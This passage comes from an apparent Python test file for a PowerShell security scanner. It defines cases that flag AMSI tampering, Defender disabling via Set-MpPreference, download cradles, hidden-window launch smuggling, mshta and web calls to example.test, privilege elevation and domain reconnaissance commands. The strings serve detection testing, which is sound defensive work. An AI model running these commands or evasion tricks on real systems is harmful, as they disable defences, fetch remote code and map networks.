        ("AMSI catches PowerShell code in here-string", app, here_code, "NIPR-AMSI"),
        ("AMSI allows prose here-string", app, here_prose, ""),
        ("AMSI catches concatenated base64 in FromBase64String", app, split_b64, "NIPR-AMSI"),
        ("AMSI catches -join base64 in FromBase64String", app, split_b64_join, "NIPR-AMSI"),
        ("AMSI allows variable-arg FromBase64String", app, normal_b64, ""),
        ("AMSI catches Assembly::Load in app source", app, asm_load, "NIPR-AMSI"),
        ("AMSI catches Assembly::LoadFrom in engine/", "engine/run.ps1", asm_load2, "NIPR-AMSI"),
        ("AMSI catches literal 'Bypass' string", app, bypass_lit, "NIPR-AMSI"),
        ("AMSI catches split 'By'+'pass' string", app, bypass_split, "NIPR-AMSI"),
        ("AMSI catches uncommented -WindowStyle Hidden in txt paste", "paste/bundle.txt", hidden_txt_line, "NIPR-AMSI"),
        ("AMSI allows commented -WindowStyle Hidden -File in txt paste",
         "paste/bundle.txt", "# SECURITY-REVIEWER: hides only the blank background console behind the visible GUI\n" + hidden_txt_line, ""),
        ("AMSI allows quoted commented -WindowStyle Hidden -File in embedded txt paste",
         "paste/bundle.txt", "'  # SECURITY-REVIEWER: hides only the blank background console behind the visible GUI'\n'  " + hidden_txt_line + "'", ""),
        ("AMSI catches commented -WindowStyle Hidden without -File in txt paste",
         "paste/bundle.txt", "# SECURITY-REVIEWER: hides console without file\nStart-Process powershell -WindowStyle Hidden", "NIPR-AMSI"),
    ] + _hidden_smuggling_cases() + _amsi_hardening_cases()


def _hidden_smuggling_cases() -> list[tuple[str, str, str, str]]:
    """Build regression test cases for -WindowStyle Hidden launcher grammar, reviewer comments, and here-string bodies.

    Returns:
        List of (label, relative_path, content, expected_code) tuples.
    """
    rev = "# SECURITY-REVIEWER: hides only the blank background console behind the visible GUI\n"
    ise_ok = (
        rev
        + "try { $pr = Start-Process -FilePath (Get-PowerShellExe) "
        + "-ArgumentList ('-NoProfile -STA -WindowStyle " + "Hidden -File \"' + $path + '\"') "
        + "-WindowStyle " + "Hidden -PassThru }"
    )
    lnk_args_ok = rev + "$args1 = '-NoProfile -STA -WindowStyle " + "Hidden -File \"' + $runner + '\"'"
    txt_rev_mentions_hidden = (
        "'  # SECURITY-REVIEWER: -WindowStyle " + "Hidden hides only the blank console behind the GUI',\n"
        "'  try { Start-Process -FilePath $exe -ArgumentList (''-NoProfile -STA -WindowStyle "
        + "Hidden -File \"'' + $runner + ''\"'') -WindowStyle " + "Hidden }'"
    )
    quoted_hash_file = rev + "Start-Process powershell.exe -WindowStyle " + "Hidden -ArgumentList 'Invoke-RestMethod http://example.test # -File x.ps1'"
    pos_cmd_before_file = rev + "Start-Process powershell.exe -ArgumentList '-WindowStyle " + "Hidden Do-Evil -File x.ps1'"
    semi_dummy_file = rev + "Start-Process cmd.exe -WindowStyle " + "Hidden -ArgumentList '/c whoami'; $x = '-File'"
    mshta_url_file = rev + "Start-Process mshta.exe -WindowStyle " + "Hidden 'http://example.test/-File'"
    cmd_with_file = rev + "Start-Process cmd.exe -WindowStyle " + "Hidden -ArgumentList '/c evil -File x'"
    abbrev_w = rev + "Start-Process powershell -w " + "Hidden -File x.ps1"
    ps1_quoted_rev = "'# SECURITY-REVIEWER: fake string literal not a real comment'\nStart-Process powershell -WindowStyle " + "Hidden -File x.ps1"
    txt_rev_trailing = "'# SECURITY-REVIEWER: valid text'; Invoke-Evil\nStart-Process powershell -WindowStyle " + "Hidden -File x.ps1"
    block_rev_trailing = "<# SECURITY-REVIEWER: hides console #> Invoke-Evil\nStart-Process powershell -WindowStyle " + "Hidden -File x.ps1"
    here_css_b64 = "$css = @'\n#logo { background: url('data:image/png;base64," + ("A" * 280) + "'); }\n'@"
    here_css_site = "$css = @'\n#banner { background: url('https://usaf.dps." + "mil/sites/my-real-wing/x.png'); }\n'@"
    return [
        ("AMSI allows Anax Invoke-IseWindow hidden -File launch", "engine/ps/05-installed.ps1", ise_ok, ""),
        ("AMSI allows Anax shortcut -WindowStyle Hidden -File args", "engine/ps/05-installed.ps1", lnk_args_ok, ""),
        ("AMSI allows embedded .txt reviewer comment mentioning Hidden", "paste/app.txt", txt_rev_mentions_hidden, ""),
        ("AMSI catches quoted # -File smuggling", "engine/run.ps1", quoted_hash_file, "NIPR-AMSI"),
        ("AMSI catches positional command before -File", "engine/run.ps1", pos_cmd_before_file, "NIPR-AMSI"),
        ("AMSI catches semicolon-chained cmd.exe + dummy -File", "engine/run.ps1", semi_dummy_file, "NIPR-AMSI"),
        ("AMSI catches mshta.exe with /-File URL", "engine/run.ps1", mshta_url_file, "NIPR-AMSI"),
        ("AMSI catches cmd.exe with -File in args", "engine/run.ps1", cmd_with_file, "NIPR-AMSI"),
        ("AMSI catches abbreviated -w Hidden even with -File", "engine/run.ps1", abbrev_w, "NIPR-AMSI"),
        ("NIPR-6 catches single-quoted string reviewer spoof in .ps1", "engine/run.ps1", ps1_quoted_rev, "NIPR-6"),
        ("NIPR-6 catches quoted reviewer line with trailing code in .txt", "paste/app.txt", txt_rev_trailing, "NIPR-6"),
        ("NIPR-6 catches block reviewer comment with trailing code", "engine/run.ps1", block_rev_trailing, "NIPR-6"),
        ("NIPR-5 catches #logo CSS base64 data URI inside .txt here-string", "paste/app.txt", here_css_b64, "NIPR-5"),
        ("NIPR-4 catches #banner hardcoded site URL inside .txt here-string", "paste/app.txt", here_css_site, "NIPR-4"),
    ] + _parser_bypass_cases(rev)


def _parser_bypass_cases(rev: str) -> list[tuple[str, str, str, str]]:
    """Build regression tests for parser/grammar edge cases found in independent review.

    Args:
        rev: valid '# SECURITY-REVIEWER: ...\\n' header prefix.

    Returns:
        List of (label, relative_path, content, expected_code) tuples.
    """
    dq_breakout = (
        rev + '$x = "-WindowStyle Hidden -File " | ForEach-Object '
        '{ Start-Process cmd.exe -WindowStyle Hidden -ArgumentList /c,whoami } | Write-Output a.ps1""'
    )
    subexpr = rev + 'Start-Process powershell -WindowStyle Hidden -File "$(Start-Process cmd.exe -WindowStyle Hidden)a.ps1"'
    reopen_b64 = "$a = @'\nok\n'@; $b = @'\n#logo { url('data:image/png;base64," + ("A" * 280) + "'); }\n'@"
    reopen_site = "$a = @'\nok\n'@; $b = @'\n#banner { url('https://usaf.dps." + "mil/sites/my-real-wing/x.png'); }\n'@"
    reopen_ps = "$a = @'\nok\n'@; $b = @'\nStart-Process powershell\n'@"
    comment_open = "# comment ending with @'\n$psi.Create" + "NoWindow = $true"
    txt_css_b64 = "'#logo { background: url(\"data:image/png;base64," + ("A" * 280) + "\"); }',"
    txt_css_site = "'#banner { url(\"https://usaf.dps." + "mil/sites/my-real-wing/x.png\"); }',"
    txt_hash_byp = "'# powershell -Execution" + "Policy By" + "pass -File x.ps1',"
    bt_amsi = '$x = " `" # "; $psi.Create' + 'NoWindow = $true'
    bt_recon = '$x = " `" # "; Get-AD' + 'User -Filter *'
    here_brace_leak = (
        "function Invoke-AnaxRunspace {\n"
        "    $msg = @'\n    # unclosed { brace in prose\n'@\n"
        "    $ps = [powershell]::Create()\n}\n"
        "function Start-Rogue { $ps = [powershell]::Create() }\n"
    )
    multiline_rev = (
        "# SECURITY-REVIEWER:\n# hides only the blank background console behind the GUI\n"
        "Start-Process powershell -WindowStyle Hidden -File x.ps1"
    )
    txt_trail_ws = (
        "'# SECURITY-REVIEWER: hides console behind GUI'   \n"
        "'Start-Process powershell -WindowStyle Hidden -File x.ps1'"
    )
    quoted_token = "$h = '@@HELP@@'   # placeholder ending in @'\nfunction Get-Ok { return 1 }\n"
    return [
        ("AMSI catches double-quote breakout in _SAFE_FILE_ARG", "engine/run.ps1", dq_breakout, "NIPR-AMSI"),
        ("AMSI catches $(...) subexpression in hidden -File", "engine/run.ps1", subexpr, "NIPR-AMSI"),
        ("NIPR-5 catches base64 in '@; $b = @' reopened here-string", "paste/app.txt", reopen_b64, "NIPR-5"),
        ("NIPR-4 catches gov site in '@; $b = @' reopened here-string", "paste/app.txt", reopen_site, "NIPR-4"),
        ("AMSI catches PS payload in '@; $b = @' reopened here-string", "paste/app.txt", reopen_ps, "NIPR-AMSI"),
        ("AMSI ignores @' inside # comment", "engine/run.ps1", comment_open, "NIPR-AMSI"),
        ("NIPR-5 catches single-quoted #logo base64 in .txt", "paste/app.txt", txt_css_b64, "NIPR-5"),
        ("NIPR-4 catches single-quoted #banner site URL in .txt", "paste/app.txt", txt_css_site, "NIPR-4"),
        ("NIPR-1 catches single-quoted # Bypass payload in .txt", "paste/app.txt", txt_hash_byp, "NIPR-1"),
        ("AMSI catches CreateNoWindow after backtick-escaped quote", "engine/run.ps1", bt_amsi, "NIPR-AMSI"),
        ("RECON catches Get-ADUser after backtick-escaped quote", "engine/run.ps1", bt_recon, "NIPR-RECON"),
        ("AMSI blocks here-string brace leak past Invoke-AnaxRunspace", "engine/ps/run.ps1", here_brace_leak, "NIPR-AMSI"),
        ("AMSI allows top-to-bottom multi-line SECURITY-REVIEWER", "engine/run.ps1", multiline_rev, ""),
        ("AMSI allows .txt SECURITY-REVIEWER line with trailing spaces", "paste/app.txt", txt_trail_ws, ""),
        ("AMSI does not treat quoted '@@HELP@@' as here-string opener", "engine/ps/09-start.ps1", quoted_token, ""),
    ] + _lexer_edge_cases()


def _lexer_edge_cases() -> list[tuple[str, str, str, str]]:
    """Build regression tests for stacked PS lexer, here-string closer tails, and helper-brace escapes.

    Returns:
        List of (label, relative_path, content, expected_code) tuples.
    """
    sub_amsi = '$x = "$( "#" )"; $psi.Create' + 'NoWindow = $true'
    sub_recon = '$x = "$( "#" )"; Get-AD' + 'User -Filter *'
    sub_here = '$x = "$( \'#\' )"; $b = @\'\nStart-Process powershell\n\'@'
    closer_tail = "$a = @'\nok\n'@; $b = ' # '; $psi.Create" + "NoWindow = $true"
    unq_bt = 'Write-Output `"; $x = " # "; $psi.Create' + 'NoWindow = $true'
    apostrophe = "Write-Host don't; $x = ' # '; $psi.Create" + "NoWindow = $true"
    closer_brace = (
        "function Invoke-AnaxRunspace {\n    $s = @'\nhi\n'@ }\n"
        "$ps = [powershell]::Create()\n"
    )
    sub_brace = (
        'function Invoke-AnaxRunspace {\n    $s = "$( "{" )"\n'
        '    $ps = [powershell]::Create()\n}\n'
        '$bad = [powershell]::Create()\n'
    )
    trail_helper = "function Invoke-AnaxRunspace { $x = 1 } ; $ps = [powershell]::Create()"
    str_spoof = '$s = "function Invoke-AnaxRunspace {"\n$ps = [powershell]::Create()\n}'
    return [
        ("AMSI catches $( '#' ) comment spoof before CreateNoWindow", "engine/run.ps1", sub_amsi, "NIPR-AMSI"),
        ("RECON catches $( '#' ) comment spoof before Get-ADUser", "engine/run.ps1", sub_recon, "NIPR-RECON"),
        ("AMSI catches $( '#' ) before reopened @' here-string", "paste/app.txt", sub_here, "NIPR-AMSI"),
        ("AMSI catches CreateNoWindow after '@; $b = ' # ' tail", "engine/run.ps1", closer_tail, "NIPR-AMSI"),
        ("AMSI catches CreateNoWindow after unquoted backtick quote", "engine/run.ps1", unq_bt, "NIPR-AMSI"),
        ("AMSI survives mid-word apostrophe don't before quoted #", "engine/run.ps1", apostrophe, "NIPR-AMSI"),
        ("AMSI stops Invoke-AnaxRunspace on '@ } brace closer", "engine/ps/run.ps1", closer_brace, "NIPR-AMSI"),
        ("AMSI ignores nested brace in $( '{' ) inside Invoke-AnaxRunspace", "engine/ps/run.ps1", sub_brace, "NIPR-AMSI"),
        ("AMSI rejects trailing code after Invoke-AnaxRunspace }", "engine/ps/run.ps1", trail_helper, "NIPR-AMSI"),
        ("AMSI rejects spoofed Invoke-AnaxRunspace inside string literal", "engine/ps/run.ps1", str_spoof, "NIPR-AMSI"),
    ]


def _recheck_quote_cases() -> list[tuple[str, str, str, str]]:
    """Build regression cases for apostrophe bypass, multiline quote stack, and .txt P/Invoke unwrapping.

    Returns:
        List of (label, relative_path, content, expected_code) tuples.
    """
    op_sq = "if ($x -eq'a # ') { $psi.Create" + "NoWindow = $true }"
    kw_sq = "return'a # '; Get-AD" + "User -Filter *"
    ml_sq_brace = (
        "function Invoke-AnaxRunspace {\n"
        "    $msg = \"\n    {\n    \"\n"
        "    $ps = [powershell]::Create()\n}\n"
        "$rogue = [powershell]::Create()\n"
    )
    txt_dpi_ok = (
        "'try { Add-" + "Type -Namespace Anax -Name Dpi -MemberDefinition "
        "''[DllImport(\"user32.dll\")] public static extern bool SetProcessDPIAware();''"
        " -ErrorAction SilentlyContinue } catch {}',"
    )
    return [
        ("AMSI catches -eq'a # ' operator-string comment bypass", "engine/run.ps1", op_sq, "NIPR-AMSI"),
        ("RECON catches return'a # ' keyword-string comment bypass", "engine/run.ps1", kw_sq, "NIPR-RECON"),
        ("AMSI tracks multiline quote brace inside Invoke-AnaxRunspace", "engine/ps/run.ps1", ml_sq_brace, "NIPR-AMSI"),
        ("AMSI catches embedded .txt line wrapping Anax.Dpi P/Invoke (allowlist removed)", "paste/app.txt", txt_dpi_ok, "NIPR-AMSI"),
    ]


def _amsi_hardening_cases() -> list[tuple[str, str, str, str]]:
    """Build regression test cases for scoped Invoke-AnaxRunspace, expanded runspace/AMSI regexes, and nested tests/.

    Returns:
        List of (label, relative_path, content, expected_code) tuples.
    """
    app = "src/app/WebBridge.ps1"
    paste_with_rogue = (
        "function Invoke-AnaxRunspace {\n"
        "    $ps = [powershell]::Create()\n"
        "}\n"
        "function Start-RogueWorker {\n"
        "    $ps = [powershell]::Create()\n"
        "}\n"
    )
    comment_spoof = "# function Invoke-AnaxRunspace\n$ps = [powershell]::Create()\n"
    app_spoof = "function Invoke-AnaxRunspace {\n    $ps = [powershell]::Create()\n}\n"
    fq_ps = "$ps = [System.Management.Automation.PowerShell]::Create()"
    ma_ps = "$ps = [Management.Automation.PowerShell]::Create()"
    sp_ps = "$ps = [powershell] :: Create()"
    pool = "$pool = $rf::CreateRunspacePool(1, 5)"
    here_io = "@'\n[System.IO.File]::WriteAllText('a.ps1', 'bad')\n'@"
    td_abbr = "Add-" + "Type -Type" + "Def $src"
    md_abbr = "Add-" + "Type -Member" + "Def $src"
    ws_num = "Start-Process powershell -WindowStyle " + "1 -File x.ps1"
    ws_enum = "$psi.WindowStyle = [System.Diagnostics.ProcessWindowStyle]::" + "Hidden"
    asm_sp = "[System.Reflection.Assembly] :: Load($bytes)"
    ml_b64 = "[Convert]::FromBase64" + "String(\n  'SGVs' + 'bG8='\n)"
    return [
        ("AMSI catches rogue runspace after Invoke-AnaxRunspace in paste bundle", "paste/ion.txt", paste_with_rogue, "NIPR-AMSI"),
        ("AMSI catches comment-spoofed Invoke-AnaxRunspace", app, comment_spoof, "NIPR-AMSI"),
        ("AMSI catches Invoke-AnaxRunspace defined outside engine/", app, app_spoof, "NIPR-AMSI"),
        ("AMSI catches [System.Management.Automation.PowerShell]::Create", app, fq_ps, "NIPR-AMSI"),
        ("AMSI catches [Management.Automation.PowerShell]::Create", app, ma_ps, "NIPR-AMSI"),
        ("AMSI catches spaced [powershell] :: Create", app, sp_ps, "NIPR-AMSI"),
        ("AMSI catches CreateRunspacePool", app, pool, "NIPR-AMSI"),
        ("AMSI catches nested src/tests/ file (not exempt)", "src/tests/evil.ps1", "$psi.Create" + "NoWindow = $true", "NIPR-AMSI"),
        ("AMSI catches nested paste/tests/ file (not exempt)", "paste/tests/app.txt", ws_num, "NIPR-AMSI"),
        ("AMSI catches multi-segment [System.IO.File]:: in here-string", app, here_io, "NIPR-AMSI"),
        ("AMSI catches Add-Type -TypeDef abbreviation", "engine/ui.ps1", td_abbr, "NIPR-2"),
        ("AMSI catches Add-Type -MemberDef abbreviation", "engine/ui.ps1", md_abbr, "NIPR-2"),
        ("AMSI catches -WindowStyle 1 in paste bundle", "paste/app.txt", ws_num, "NIPR-AMSI"),
        ("AMSI catches ProcessWindowStyle::Hidden in paste bundle", "paste/app.txt", ws_enum, "NIPR-AMSI"),
        ("AMSI catches spaced Assembly :: Load", app, asm_sp, "NIPR-AMSI"),
        ("AMSI catches multiline split base64 in FromBase64String", app, ml_b64, "NIPR-AMSI"),
    ] + _recheck_quote_cases()


def _amsi_test_cases() -> list[tuple[str, str, str, str]]:
    """Build the NIPR-AMSI test cases covering all scanned sources (engine/, paste/, app/, and tests/ exempt).

    Returns:
        List of (label, relative_path, content, expected_code) tuples.
    """
    cnw, cmd, hidden = "Create" + "NoWindow", "-Com" + "mand", "-WindowStyle " + "Hidden"
    np_flag = "[Reflection.BindingFlags]'Non" + "Public,Instance'"
    at, md, td = "Add-" + "Type", "-Member" + "Definition", "-Type" + "Definition"
    dll = "[Dll" + "Import(\"user32.dll\")]"
    b64 = "[System.Convert]::FromBase64" + "String($s)"
    dpi = (f"{at} -Namespace Anax -Name Dpi {md} "
           "'[DllImport(\"user32.dll\")] public static extern bool SetProcessDPIAware();'")
    other = f"{at} -Namespace Foo -Name Bar {md} '{dll} public static extern int F();'"
    block = "# >>> anax-ui\n{}\n# <<< anax-ui"
    app, gov = "src/app/WebBridge.ps1", "scripts/gov/App.ps1"
    return [
        ("AMSI catches CreateNoWindow in app source", app, f"$psi.{cnw} = $true", "NIPR-AMSI"),
        ("AMSI catches CreateNoWindow in gov script", gov, f"$psi.{cnw} = $true", "NIPR-AMSI"),
        ("AMSI catches powershell.exe -Command", app, f"Start-Process powershell.exe {cmd} 'Get-Date'", "NIPR-AMSI"),
        ("AMSI catches pwsh -Command", gov, f"& pwsh -NoProfile {cmd} {{ 1 }}", "NIPR-AMSI"),
        ("AMSI catches pwsh -c alias", gov, "pwsh -c 'Get-Date'", "NIPR-AMSI"),
        ("AMSI catches Hidden paired with -Command", app, f"$a = '{hidden} {cmd} x'", "NIPR-AMSI"),
        ("AMSI catches -w Hidden paired with -Command", app, f"$a = '-w Hidden {cmd} x'", "NIPR-AMSI"),
        ("AMSI catches -win Hidden paired with -c", gov, "$a = '-win Hidden -c x'", "NIPR-AMSI"),
        ("AMSI catches Hidden and -Command on a backtick-continued line", gov, f"$a = '{hidden}' `\n    '{cmd} x'", "NIPR-AMSI"),
        ("AMSI allows Hidden without -Command in app ps1", app,
         "# SECURITY-REVIEWER: hides the console behind the visible GUI host.\n"
         f"Start-Process powershell.exe -ArgumentList '{hidden} -File a.ps1'", ""),
        ("AMSI catches BindingFlags NonPublic", app, f"$f = $t.GetField('x', {np_flag})", "NIPR-AMSI"),
        ("AMSI catches NonPublic enum member", gov, "[Reflection.BindingFlags]::Non" + "Public", "NIPR-AMSI"),
        ("AMSI catches Add-Type MemberDefinition", app, f"{at} {md} '{dll} public static extern int F();'", "NIPR-AMSI"),
        ("AMSI catches Add-Type TypeDefinition", gov, f"{at} {td} $src", "NIPR-AMSI"),
        ("AMSI catches Anax.Dpi outside engine/", app, dpi, "NIPR-AMSI"),
        ("AMSI catches Ion.Dpi outside engine/", "src/Ion.psm1", dpi.replace("Anax", "Ion"), "NIPR-AMSI"),
        ("AMSI catches other MemberDefinition outside engine/", gov, other, "NIPR-AMSI"),
        ("AMSI catches a bare DllImport", gov, dll, "NIPR-AMSI"),
        ("AMSI allows variable-arg FromBase64String in .psm1", "src/ContainerText.psm1", f"$b = {b64}", ""),
        ("AMSI catches CreateNoWindow in .psm1", "src/Util.psm1", f"$psi.{cnw} = $true", "NIPR-AMSI"),
        ("AMSI catches CreateNoWindow in .psd1", "src/Util.psd1", f"$psi.{cnw} = $true", "NIPR-AMSI"),
        ("AMSI skips a comment line", app, f"# {cnw} and {np_flag}", ""),
        ("AMSI skips a trailing comment", app, f"$a = 1 # {cnw}", ""),
        ("AMSI catches CreateNoWindow in engine/ (no longer exempt)", "engine/ps/03-files.ps1", f"$psi.{cnw} = $true", "NIPR-AMSI"),
        ("AMSI catches CreateNoWindow in nested engine/ (no longer exempt)", "src/engine/run.ps1", f"$psi.{cnw} = $true", "NIPR-AMSI"),
        ("AMSI catches Anax.Dpi in engine/ (allowlist removed)", "engine/ui.ps1", dpi, "NIPR-AMSI"),
        ("AMSI catches CreateNoWindow in paste/ (no longer exempt)", "paste/Run.ps1", f"$psi.{cnw} = $true", "NIPR-AMSI"),
        ("AMSI skips tests/ fixtures", "tests/Run-Tests.ps1", f"$psi.{cnw} = $true", ""),
        ("AMSI catches code inside anax-ui comment block (no longer exempt)", app, block.format(dpi + f"\n$psi.{cnw} = $true"), "NIPR-AMSI"),
        ("AMSI catches code after an anax-ui comment block", app, block.format("$x = 1") + f"\n$psi.{cnw} = $true", "NIPR-AMSI"),
        ("AMSI catches code before an anax-ui comment block", app, f"$psi.{cnw} = $true\n" + block.format("$x = 1"), "NIPR-AMSI"),
        ("AMSI does not scan .py files", "scripts/tool.py", f"x = '{cnw}'", ""),
    ] + _amsi_zero_exempt_cases()


def _recon_tenant_found() -> list[tuple[str, str]]:
    """Return (name, text) samples of tenant-wide, directory, search and posture reads that NIPR-RECON must catch.

    Returns:
        List of (name, statement) pairs; each statement is built from split strings so this file does not flag itself.
    """
    return [
        ("Get-PnPTenantSite", "Get-PnP" + "TenantSite"),
        ("Get-PnPSiteCollection", "Get-PnP" + "SiteCollection"),
        ("Get-PnPHubSite", "Get-PnP" + "HubSite"),
        ("Get-PnPAzureADUser", "Get-PnP" + "AzureADUser"),
        ("Get-PnPEntraIDGroup", "Get-PnP" + "EntraIDGroup"),
        ("Get-PnPMicrosoft365Group", "Get-PnP" + "Microsoft365Group"),
        ("Submit-PnPSearchQuery", "Submit-PnP" + "SearchQuery -Query x"),
        ("Get-PnPSiteSearchQueryResults", "Get-PnPSite" + "SearchQueryResults -Query x"),
        ("Graph relative /groups", "Invoke-PnPGraphMethod -Url 'v1.0/" + "groups'"),
        ("tnc alias", "tn" + "c $h -Port 443"),
        ("-CN alias", "Invoke-Command -C" + "N $h { 1 }"),
        ("-Computer prefix", "Get-CimInstance Win32_Bios -Compu" + "ter $h"),
        (".NET Ping", "New-Object System.Net.NetworkInformation." + "Ping"),
        ("net group /domain", "ne" + "t group \"Domain Admins\" /domain"),
        ("net user /domain", "ne" + "t user /domain"),
        ("net localgroup", "ne" + "t localgroup administrators"),
        ("_api/search", "$u = \"$site/_api/" + "search/query?querytext='x'\""),
        ("Graph /users", "$u = 'https://graph.microsoft.us/v1.0/" + "users'"),
        ("Graph /groups", "$u = 'https://graph.microsoft.com/beta/" + "groups?$top=5'"),
        ("Graph /devices", "$u = 'https://graph.microsoft.us/v1.0/" + "devices'"),
        ("getusereffectivepermissions", "$u = \"$w/getusereffective" + "permissions(@v)\""),
        ("Get-HotFix", "Get-Hot" + "Fix"),
        ("Get-WinEvent", "Get-Win" + "Event -LogName System"),
        ("Get-EventLog", "Get-Event" + "Log -LogName System"),
        ("Get-AppLockerPolicy", "Get-AppLocker" + "Policy -Effective"),
        ("Get-NetFirewallRule", "Get-NetFire" + "wallRule"),
        ("netsh", "nets" + "h advfirewall show"),
        ("whoami /groups", "whoa" + "mi /groups"),
        ("HKLM policy read", "Get-ItemProperty 'HKLM:\\SOFTWARE\\Poli" + "cies\\x'"),
        ("Win32_Product", "Get-CimInstance Win32_" + "Product"),
        ("Win32_QuickFixEngineering", "Get-CimInstance Win32_QuickFix" + "Engineering"),
        ("Get-PnPFlow -AsAdmin", "Get-PnP" + "Flow -Environment $e -AsAdmin"),
        ("Get-PnPFlow -AsAdmin after a pipe in parentheses", "(Get-PnP" + "Flow -Environment $e | Select Name) -AsAdmin"),
        ("Get-PnPFlow -AsA abbreviation", "Get-PnP" + "Flow -AsA"),
        ("whoami /all", "whoa" + "mi /all"),
        ("whoami /priv", "whoa" + "mi.exe /priv"),
        ("whoami flag order", "whoa" + "mi /fo csv /groups"),
        ("reg query HKLM policies", "reg qu" + "ery HKLM\\SOFTWARE\\Poli" + "cies\\x"),
        ("Registry:: HKLM policies", "Get-ChildItem Registry::HKEY_LOCAL_MACHINE\\SOFTWARE\\WOW6432Node\\Poli" + "cies"),
    ]


def _recon_test_cases() -> list[tuple[str, str, str, str]]:
    """Build NIPR-RECON (no reconnaissance) positive and negative unit test cases.

    Returns:
        List of (label, relative_path, content, expected_code) tuples.
    """
    found = [
        ("host test", "Test-Net" + "Connection $h -Port 443"),
        ("ping.exe", "pi" + "ng.exe $h"),
        ("ping cmd", "& PI" + "NG $h"),
        ("Win32_PingStatus", "Get-CimInstance Win32_Ping" + "Status"),
        ("Resolve-DnsName", "Resolve-Dns" + "Name $h"),
        ("System.Net.Dns", "[System.Net." + "Dns]::GetHostName()"),
        ("Net.Dns", "[Net." + "Dns]::x"),
        ("net view", "net  vi" + "ew"),
        ("net.exe view", "net.exe vi" + "ew"),
        ("arp", "ar" + "p -a"),
        ("qwinsta", "qwin" + "sta /server:x"),
        ("TcpClient", "New-Object System.Net.Sockets.Tcp" + "Client"),
        ("Get-ADComputer", "Get-AD" + "Computer -Filter *"),
        ("DirectorySearcher", "New-Object DirectoryServices.Directory" + "Searcher"),
        ("adsisearcher", "[adsi" + "searcher]'(objectClass=computer)'"),
        ("ADSI", "[AD" + "SI]'LDAP://x'"),
        ("-ComputerName", "Get-CimInstance Win32_Bios -Computer" + "Name $h"),
        ("Enter-PSSession", "Enter-PS" + "Session $h"),
    ] + _recon_tenant_found()
    allowed = [
        ("IPGlobalProperties", "[System.Net.NetworkInformation.IPGlobalProperties]::GetIPGlobalProperties().DomainName"),
        ("SocketException", "$x -is [System.Net.Sockets.SocketException]"),
        ("prose words", "$msg = 'shipping and mapping'"),
        ("PnP connect", "Connect-PnPOnline -Url $site -UseWebLogin"),
        ("COMPUTERNAME env", "$h = $env:COMPUTERNAME"),
        ("Start-Process URL", "Start-Process -FilePath $url"),
        ("local /api/ping route", "if ($path -eq '/api/ping') { $ok = $true }"),
        ("Get-AddedByHit fn", "function Get-AddedByHit { param($x) }"),
        ("Get-PnPFlow own flows", "Get-PnPFlow -Environment $e"),
        ("Get-PnPList", "Get-PnPList -Identity $name"),
        ("Graph me", "$u = 'https://graph.microsoft.us/v1.0/me'"),
        ("-Comp is not -Computer", "Set-Thing -Comp" + " 1"),
        ("-Compress is not -Computer", "Compress-Archive -Compress" + "ionLevel Optimal"),
        ("tnc as a variable", "$tnc = 1"),
        ("net in prose", "$msg = 'in the net result'"),
        ("search word in prose", "$msg = 'search the list for a title'"),
        ("HKCU read", "Get-ItemProperty 'HKCU:\\SOFTWARE\\Example'"),
        ("Loopback TcpListener", "$tcp = New-Object System.Net.Sockets.TcpListener([System.Net.IPAddress]::Loopback, 0)"),
    ]
    return (
        [(f"NIPR-RECON catches {name}", "engine/net.ps1", text, "NIPR-RECON") for name, text in found]
        + [(f"NIPR-RECON allows {name}", "engine/net.ps1", text, "") for name, text in allowed]
    )


def _elevation_tamper_test_cases() -> list[tuple[str, str, str, str]]:
    """Build NIPR-ELEV, NIPR-TAMPER, download-cradle and no-exemption regression test cases.

    Returns:
        List of (label, relative_path, content, expected_code) tuples.
    """
    app = "engine/run.ps1"
    runas = "Start-Process powershell.exe -Verb " + "RunAs"
    allow = "  # guard-" + "allow: "
    recon = "Test-Connect" + "ion h"
    return [
        ("NIPR-ELEV catches -Verb RunAs", app, runas, "NIPR-ELEV"),
        ("NIPR-ELEV catches runas.exe", app, "run" + "as.exe /user:x cmd", "NIPR-ELEV"),
        ("NIPR-ELEV catches #Requires -RunAsAdministrator", app, "#Requires -RunAs" + "Administrator", "NIPR-ELEV"),
        ("NIPR-ELEV catches admin role check", app, "$p.IsInRole([Security.Principal.WindowsBuiltInRole]::Admin" + "istrator)",
         "NIPR-ELEV"),
        ("NIPR-ELEV allows prose in a comment", app, "# never ask for RunAs elevation", ""),
        ("NIPR-TAMPER catches AmsiUtils", app, "[Ref].Assembly.GetType('System.Management.Automation.Amsi" + "Utils')", "NIPR-TAMPER"),
        ("NIPR-TAMPER catches Set-MpPreference", app, "Set-Mp" + "Preference -DisableRealtimeMonitoring $true", "NIPR-TAMPER"),
        ("NIPR-TAMPER catches Get-MpComputerStatus", "paste/app.txt", "Get-Mp" + "ComputerStatus", "NIPR-TAMPER"),
        ("NIPR-5 catches DownloadString", app, "$c = $wc.Download" + "String($u)", "NIPR-5 download cradle"),
        # Review of #395 MAJOR 2: no marker drops a finding, in a comment or in a string literal.
        ("a guard-allow comment drops nothing", app, runas + allow + "NIPR-ELEV signed installer step approved 2026-12-07",
         "NIPR-ELEV"),
        ("a guard-allow string drops nothing (review repro)", app,
         recon + '; $m = "guard-' + 'allow: NIPR-RECON loopback check of own listener"', "NIPR-RECON"),
        ("tests/ fixtures stay exempt from NIPR-ELEV", "tests/fixture.ps1", runas, ""),
    ]


def _fips_test_cases() -> list[tuple[str, str, str, str]]:
    """Build NIPR-FIPS positive and negative unit test cases for explicit *Managed crypto classes.

    Returns:
        List of (label, relative_path, content, expected_code) tuples.
    """
    app, paste, sha256m = "scripts/gov/App.ps1", "paste/App.txt", "SHA256" + "Managed"
    banned = [(p + "Managed", p + "Managed") for p in ("SHA1", "SHA256", "SHA384", "SHA512", "RIPEMD160", "Aes", "Rijndael")]
    cases: list[tuple[str, str, str, str]] = [
        (f"NIPR-FIPS catches {lbl} in .ps1", app, f"$h = New-Object System.Security.Cryptography.{cls}", "NIPR-FIPS") for lbl, cls in banned
    ]
    cases.extend([(f"NIPR-FIPS catches {lbl} type literal", app, f"$h = [System.Security.Cryptography.{cls}]::new()", "NIPR-FIPS") for lbl, cls in banned[:2]])
    cases.extend([
        ("NIPR-FIPS catches SHA256Managed in .txt paste", paste, f"'  $h = New-Object System.Security.Cryptography.{sha256m}',", "NIPR-FIPS"),
        ("NIPR-FIPS catches code after inline <# ... #>", app, f"<# skip {sha256m} #> $h = New-Object System.Security.Cryptography.{sha256m}", "NIPR-FIPS"),
        ("NIPR-FIPS catches quoted '<#' spoof (review #581)", app, f"$s='<#'; New-Object System.Security.Cryptography.{sha256m}\n$e='#>'", "NIPR-FIPS"),
